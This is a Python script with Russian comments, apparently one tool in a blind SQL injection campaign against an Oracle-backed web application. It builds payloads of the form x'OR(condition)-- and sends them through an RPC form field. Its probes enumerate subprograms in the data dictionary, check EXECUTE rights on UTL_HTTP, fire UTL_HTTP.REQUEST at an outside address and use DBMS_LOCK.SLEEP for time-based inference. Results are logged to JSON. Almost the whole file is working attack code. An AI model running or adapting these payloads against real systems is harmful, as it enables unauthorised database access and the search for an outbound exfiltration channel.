"""Решающая перепроверка по UTL_HTTP с квалифицированными именами (F-14).

Прежние выводы о невидимости подпрограмм опирались на неквалифицированные
имена столбцов словаря (`OWNER`, `PROCEDURE_NAME`, `FUNCTION_NAME`). В этом
контексте такие имена разрешаются не в словарь, а в область видимости
внешнего запроса приложения — поэтому результат был ложным. Здесь все
обращения к словарю квалифицированы алиасом.

Главный вопрос: действует ли `EXECUTE` на `SYS.UTL_HTTP` и, если да, чем
объясняется мгновенный отказ `UTL_HTTP.REQUEST`?

Различают две причины две пробы:

  * `UTL_HTTP.BODY_HEX_TO_STRING('41')='A'` — чистая функция без сети и
    без побочных эффектов: успех доказывает действующий `EXECUTE`;
  * `SYS.UTL_HTTP.REQUEST('http://192.0.2.1:80/')` — сетевой вызов: если
    он стартует, соединение с «тихим» адресом виснет до таймаута, а отказ
    на разборе приходит за доли секунды.

Контроль ожидания — `DBMS_LOCK.SLEEP(6)`: если функциональная форма
существует, ответ приходит через 6 секунд.

Запуск: python3 tools/grp/exec_ident2.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import log         # noqa: E402

FIO = 'Тест Тест Тест'
OVERHEAD = 8                      # «x'OR(» + условие + «)--»
MAX_PAYLOAD = 100

PROBES = [
    # --- видимость подпрограмм: квалифицированные имена ---------------------
    ('контроль: GET_HASH_VALUE видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PROCEDURE_NAME='GET_HASH_VALUE')"),
    ('подпрограмма REQUEST видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PROCEDURE_NAME='REQUEST')"),
    ('подпрограмма BODY_HEX_TO_STRING видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G"
     " WHERE G.PROCEDURE_NAME='BODY_HEX_TO_STRING')"),
    ('подпрограмма GET_BODY_CHARS видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G"
     " WHERE G.PROCEDURE_NAME='GET_BODY_CHARS')"),
    ('подпрограмма FOPEN видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PROCEDURE_NAME='FOPEN')"),
    ('подпрограмма SLEEP видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PROCEDURE_NAME='SLEEP')"),
    # --- кому принадлежит видимый UTL_HTTP ----------------------------------
    ('видимый UTL_HTTP принадлежит SYS',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.OWNER='SYS'"
     " AND G.PACKAGE_NAME='UTL_HTTP')"),
    ('в схеме приложения есть свой UTL_HTTP',
     "EXISTS(SELECT 1 FROM USER_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP')"),
    ('в схеме приложения есть свой UTL_FILE',
     "EXISTS(SELECT 1 FROM USER_OBJECTS A WHERE A.OBJECT_NAME='UTL_FILE')"),
    ('в схеме приложения есть исходник пакета UTL_HTTP',
     "EXISTS(SELECT 1 FROM USER_SOURCE A WHERE A.NAME='UTL_HTTP')"),
    # --- действует ли EXECUTE: чистая функция без сети ----------------------
    ('UTL_HTTP.BODY_HEX_TO_STRING — чистая функция (контроль EXECUTE)',
     "UTL_HTTP.BODY_HEX_TO_STRING('41')='A'"),
    ('SYS.UTL_HTTP.BODY_HEX_TO_STRING — то же через SYS',
     "SYS.UTL_HTTP.BODY_HEX_TO_STRING('41')='A'"),
    ('UTL_FILE: функция FILE_LENGTH? (контроль видимости пакета)',
     "UTL_HTTP.GET_COOKIE_SUPPORT IS NOT NULL"),
    # --- контроль измеримости ожидания --------------------------------------
    ('контроль ожидания: DBMS_LOCK.SLEEP(6)=1',
     "DBMS_LOCK.SLEEP(6)=1"),
    ('контроль ожидания: SYS.DBMS_LOCK.SLEEP(6)=1',
     "SYS.DBMS_LOCK.SLEEP(6)=1"),
]


def raw(cond):
    """Сырое тело ответа и время."""
    payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        return None, 0.0, 'нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=180)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:70]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Все обращения к словарю квалифицированы: неквалифицированные '
                 'имена столбцов в этом контексте разрешаются в область '
                 'видимости внешнего запроса приложения, и чтение даёт ложь.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_ident2.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size + OVERHEAD > MAX_PAYLOAD:
            log('%-52s условие не помещается (%d B)' % (title, size))
            state['probes'].append({'probe': title, 'result': 'не помещается'})
            save()
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
